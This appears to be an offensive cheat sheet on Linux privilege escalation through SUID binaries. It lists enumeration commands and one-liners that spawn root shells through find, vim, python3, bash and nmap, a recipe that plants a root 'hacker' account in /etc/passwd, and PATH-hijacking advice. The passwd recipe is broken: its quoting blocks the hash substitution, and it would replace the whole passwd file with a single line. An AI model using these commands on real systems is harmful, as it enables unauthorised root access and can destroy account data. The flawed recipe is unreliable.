# SUID/SGID Binary Abuse

SUID binaries execute with the file owner's privileges. When owned by root, they are direct escalation vectors if they permit arbitrary command execution, file reads, or file writes.

### Enumeration

```bash
# Find all SUID/SGID binaries
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm -u=s -type f -exec ls -la {} \; 2>/dev/null
```

### Exploitation via GTFOBins

```bash
# If find is SUID
find . -exec /bin/sh -p \;

# If vim is SUID
vim -c ':!/bin/sh'

# If python3 is SUID
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# If cp is SUID -- overwrite /etc/passwd
cp /etc/passwd /dev/shm/passwd.bak
echo 'hacker:$(openssl passwd -1 password):0:0::/root:/bin/bash' >> /dev/shm/passwd_modified
cp /dev/shm/passwd_modified /etc/passwd

# If bash is SUID
bash -p

# If nmap (old interactive mode) is SUID
nmap --interactive
!sh
```

### Custom SUID Binary Analysis

```bash
# Check what libraries a SUID binary loads
ldd /usr/local/bin/custom_suid
strace /usr/local/bin/custom_suid 2>&1 | grep -i open

# Check for relative path calls in the binary
strings /usr/local/bin/custom_suid | grep -E '^[a-z]'
ltrace /usr/local/bin/custom_suid 2>&1
```

If a SUID binary calls another program without an absolute path, you can hijack it by prepending a malicious directory to PATH.

---
